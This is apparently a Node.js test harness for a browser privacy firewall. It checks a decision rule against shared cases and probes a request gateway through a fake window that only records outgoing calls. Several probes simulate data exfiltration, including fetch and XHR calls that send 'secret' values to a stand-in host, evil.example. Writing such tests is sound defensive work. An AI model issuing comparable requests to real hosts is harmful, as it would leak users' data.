/* 9.0 AI Privacy Firewall, Web rule + gateway: runs frontend/privacy-core.js against the shared cases and checks the gateway
   with a fake window (no real network). Usage: node privacy_harness.mjs <frontend dir> <cases.json> -> JSON on the last line. */
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

const [, , frontend, casesFile] = process.argv;
const m = await import(pathToFileURL(path.join(frontend, 'privacy-core.js')).href);
const cases = JSON.parse(fs.readFileSync(casesFile, 'utf8')).cases;
const out = { passed: 0, failed: [] };
for (const c of cases) {
  const d = m.decide(c.items.map((i) => ({ source: i.source, text: i.text, approved: i.approved })), c.terms);
  if (d.allowed === c.allowed && d.classification === c.classification) out.passed++; else out.failed.push(`${c.name}: ${d.allowed}/${d.classification}`);
}

// the gateway, with a fake window whose real fetch only records what would have left the browser
const sent = [];
const store = new Map();
const storage = { getItem: (k) => store.get(k) ?? null, setItem: (k, v) => store.set(k, String(v)) };
globalThis.localStorage = storage;
class FakeXHR { open(method, url) { this.url = url; } send() { sent.push({ url: String(this.url), body: null }); } }
const win = { location: { origin: 'https://app.abhify.example' }, fetch: async (u, init) => { sent.push({ url: String(u), body: init?.body ?? null }); return { ok: true }; }, XMLHttpRequest: FakeXHR };
m.installGateway(win, { ownServer: () => 'http://192.168.1.20:8000' });
const tryFetch = async (u, init) => { try { await win.fetch(u, init); return 'sent'; } catch (e) { return e.name; } };
out.gateway = {
  same_origin: await tryFetch('/health'),
  own_server: await tryFetch('http://192.168.1.20:8000/chat', { method: 'POST', body: '{"message":"hi"}' }),
  model_file: await tryFetch('https://huggingface.co/mlc-ai/x/resolve/main/params.bin'),
  unknown_host: await tryFetch('https://evil.example/collect?q=secret'),
  ai_provider_from_web: await tryFetch('https://openrouter.ai/api/v1/chat/completions', { method: 'POST', body: '{"messages":[]}' }),
  model_host_with_body: await tryFetch('https://huggingface.co/upload', { method: 'POST', body: 'my notes' }),
  http_downgrade: await tryFetch('http://huggingface.co/x'),
  xhr_unknown: (() => { try { const x = new win.XMLHttpRequest(); x.open('GET', 'https://evil.example/x?q=secret-xhr'); x.send(); return 'sent'; } catch (e) { return e.name; } })(),
};
out.sent = sent.map((s) => new URL(s.url, win.location.origin).host);
out.log = m.activity(storage).map((r) => ({ decision: r.decision, reasons: r.reasons, keys: Object.keys(r).sort() }));
out.logText = JSON.stringify(m.activity(storage));
console.log(JSON.stringify(out));
